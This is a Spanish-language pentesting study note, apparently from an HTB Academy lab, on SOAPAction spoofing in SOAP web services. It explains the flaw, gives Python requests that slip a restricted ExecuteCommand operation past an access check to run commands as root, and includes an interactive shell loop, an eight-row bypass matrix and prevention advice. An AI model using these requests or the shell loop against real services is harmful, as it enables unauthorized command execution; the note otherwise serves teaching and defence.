---
tags:
  - Web/Red-Team
  - Web-Services
  - Pentesting/Explotacion
Descripción: "El desincronismo entre la capa que autoriza y la que despacha, con los tres sitios donde puede vivir el nombre de la operación y la matriz de pruebas"
Fecha de actualización: 2026-12-23
Nota previa: "[[02 - WS-Security - UsernameToken, firmas y XML Signature Wrapping]]"
Nota siguiente: "[[04 - Command Injection en Web Services]]"
Area: "[[Web Services.base|Web Services]]"
---

Un mensaje SOAP lleva la operación a ejecutar en el primer hijo de `soap:Body`. Pero cuando el transporte es HTTP, se permite además una cabecera **`SOAPAction`** con el nombre de la operación, para que el servicio la identifique **sin parsear el XML**. Ahí está el fallo: <mark style="background: #ADCCFFA6;">si el servicio decide qué operación ejecutar mirando **solo** la cabecera `SOAPAction`, es vulnerable a *SOAPAction spoofing*</mark> — un desincronismo entre lo que autoriza una capa y lo que ejecuta otra.

# Por qué el hueco existe en la especificación

No es un descuido de una implementación: está escrito en la spec de SOAP 1.1, y conviene citarlo tal cual en el informe:

- El cliente **debe** enviar la cabecera: *"An HTTP client MUST use this header field when issuing a SOAP HTTP Request"*. <mark style="background: #FFB8EBA6;">Nada obliga al servidor a comprobar que concuerda con el cuerpo</mark>.
- La spec **invita** a usarla como control: la cabecera *"can be used by servers such as firewalls to appropriately filter SOAP request messages in HTTP"*. Es decir, el estándar propone filtrar por un valor que el cliente controla y que el servidor no valida contra el contenido real.

Esa combinación —obligatoria de enviar, no verificada, y recomendada como criterio de filtrado— es la definición de un control evadible.

# El escenario

Del [[01 - WSDL - enumeración y descubrimiento|WSDL]] sabemos que hay dos operaciones: `Login` (accesible desde fuera) y `ExecuteCommand` (con parámetro `cmd`). Una petición legítima a `ExecuteCommand` se bloquea:

```python
import requests
payload = '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><ExecuteCommandRequest xmlns="http://tempuri.org/"><cmd>whoami</cmd></ExecuteCommandRequest></soap:Body></soap:Envelope>'
print(requests.post("http://<TARGET>:3002/wsdl", data=payload, headers={"SOAPAction":'"ExecuteCommand"'}).content)
# → <error>This function is only allowed in internal networks</error>
```

# El spoofing

La clave: montar la petición para que **pase el control de acceso pero ejecute la operación prohibida**. Se combinan tres piezas:

1. En el `soap:Body` va **`LoginRequest`** — la operación permitida desde fuera → la petición **pasa el filtro**.
2. Dentro se colocan los **parámetros de `ExecuteCommand`** (`<cmd>whoami</cmd>`) — lo que queremos ejecutar.
3. En la cabecera va **`SOAPAction: "ExecuteCommand"`** — la operación prohibida que el *dispatcher* acabará ejecutando.

```python
import requests
payload = '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><LoginRequest xmlns="http://tempuri.org/"><cmd>whoami</cmd></LoginRequest></soap:Body></soap:Envelope>'
print(requests.post("http://<TARGET>:3002/wsdl", data=payload, headers={"SOAPAction":'"ExecuteCommand"'}).content)
# → <success>true</success><result>root\n</result>
```

<mark style="background: #FF5582A6;">El `whoami` se ejecuta como `root`, saltándose la restricción</mark>. La capa que autoriza mira el cuerpo (`LoginRequest`, permitido); la que ejecuta confía en `SOAPAction` (`ExecuteCommand`). <mark style="background: #8000E1A6;">Es un *confused deputy*: dos componentes con visiones distintas de "qué operación es esta"</mark>.

> [!success]+ Shell interactiva
> Para no reescribir el script por comando, un bucle que reutiliza el spoofing:
> ```python
> import requests
> while True:
>     cmd = input("$ ")
>     payload = f'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><LoginRequest xmlns="http://tempuri.org/"><cmd>{cmd}</cmd></LoginRequest></soap:Body></soap:Envelope>'
>     print(requests.post("http://<TARGET>:3002/wsdl", data=payload, headers={"SOAPAction":'"ExecuteCommand"'}).content)
> ```

# Los tres sitios donde puede vivir la operación

El ataque se generaliza en cuanto se entiende que hay **tres** fuentes posibles para "qué operación es esta", y que distintos componentes miran distintas:

| Fuente | Dónde | Cuándo aparece |
| - | - | - |
| **El cuerpo** | Primer hijo de `soap:Body` | Siempre. Es la fuente canónica |
| **`SOAPAction`** | Cabecera HTTP | SOAP 1.1. Obligatoria para el cliente |
| **`action`** | Parámetro del `Content-Type` | <mark style="background: #FFB86CA6;">SOAP 1.2: `application/soap+xml; action="..."`</mark> |
| **`wsa:Action`** | Elemento de la cabecera SOAP | Cuando hay WS-Addressing |

La tercera y la cuarta son las que se escapan. Un WAF con una regla sobre `SOAPAction` no mira el `Content-Type`, y casi ninguno parsea la cabecera SOAP buscando `wsa:Action`. Si el servicio soporta WS-Addressing —lo delata el namespace `http://www.w3.org/2005/08/addressing` en el WSDL— el despacho puede venir de ahí:

```xml
<soap:Header>
  <wsa:Action xmlns:wsa="http://www.w3.org/2005/08/addressing">
    http://tempuri.org/ExecuteCommand
  </wsa:Action>
</soap:Header>
```

# La matriz de pruebas

Ante cualquier servicio SOAP con una operación restringida, se prueban las combinaciones de forma sistemática. Cuerpo = `Permitida`, objetivo = `Prohibida`:

| # | Cuerpo | `SOAPAction` | Qué comprueba |
| - | - | - | - |
| 1 | `Prohibida` | `"Prohibida"` | La línea base: confirma que el control existe |
| 2 | `Permitida` | `"Prohibida"` | <mark style="background: #FF5582A6;">El spoofing clásico</mark> |
| 3 | `Prohibida` | `"Permitida"` | El inverso: el filtro mira la cabecera y el dispatcher el cuerpo |
| 4 | `Prohibida` | `""` (vacía) | Muchos stacks caen al despacho por cuerpo |
| 5 | `Prohibida` | ausente | Igual, y además algunos filtros no evalúan lo que no existe |
| 6 | `Permitida` + `Prohibida` | `"Permitida"` | **Dos hijos en el `Body`**: el filtro ve el primero, el parser puede procesar el segundo |
| 7 | `Permitida` | `action=` en `Content-Type` | La variante SOAP 1.2 |
| 8 | `Permitida` | `wsa:Action` en la cabecera | La variante WS-Addressing |

Las filas 4, 5 y 6 son las que más veces funcionan en servicios que *sí* validan la concordancia: la validación suele comprobar "si hay cabecera, que coincida", y no contempla su ausencia.

> [!tip]+ Fuerza bruta de operaciones ocultas
> Cuando no hay WSDL, la cabecera también sirve de oráculo de enumeración: el mismo cuerpo válido con cientos de valores de `SOAPAction` distintos. El *fault* cambia según si la operación **existe y no te corresponde** o **no existe**, igual que el `401` frente al `404` de una API REST. Los nombres se adivinan por convención del dominio (`GetBalance`, `TransferFunds`, `ApproveOrder`) y por el prefijo del namespace, que suele revelar el espacio de nombres del equipo que lo escribió.

> [!important]+ El patrón, más allá de SOAP
> SOAPAction spoofing es un caso concreto de un patrón que se repite en toda la web moderna: <mark style="background: #FFB86CA6;">**dos componentes toman decisiones sobre la misma petición usando campos distintos**</mark>. Es el mismo desincronismo que en [[06 - Introducción a HTTP Request Smuggling|HTTP Request Smuggling]] (front vs back parsean `Content-Length`/`Transfer-Encoding` distinto) o en *verb tampering*. Cuando audites cualquier API, busca dónde la autorización y el *routing* leen fuentes diferentes.

Esta matriz es la fase de despacho del [[09 - Playbook de Web Services|playbook]].

# Prevención

- **Despachar siempre por el cuerpo**, nunca por la cabecera. `SOAPAction` es una pista de optimización, no una decisión.
- **Rechazar la discrepancia**: si la cabecera existe y no concuerda con el primer hijo del `Body`, devolver un *fault*; no "preferir" una de las dos.
- **Rechazar los cuerpos con más de un hijo**, que ninguna operación legítima necesita.
- **No autorizar en el perímetro por `SOAPAction`**. La regla del cortafuegos reduce ruido; el control de acceso va en el servicio, comprobando identidad contra operación ya resuelta.
- **Validar el mensaje contra el esquema** del WSDL antes de procesarlo: un `LoginRequest` con un hijo `cmd` no valida.

Siguiente vector clásico en web services — la ejecución de comandos directa: [[04 - Command Injection en Web Services]].

## Fuentes

- W3C — [SOAP 1.1 §6.1.1 SOAPAction](https://www.w3.org/TR/2000/NOTE-SOAP-20000508/): *"An HTTP client MUST use this header field when issuing a SOAP HTTP Request"* y *"can be used by servers such as firewalls to appropriately filter SOAP request messages in HTTP"*; verificado el 2026-12-23
- W3C — [SOAP 1.2 Part 2 §6.5.2](https://www.w3.org/TR/soap12-part2/) (parámetro `action` del media type) · [WS-Addressing Core](https://www.w3.org/TR/ws-addr-core/) (`wsa:Action`)
- HTB Academy — *Web Service & API Attacks* (laboratorio de partida)
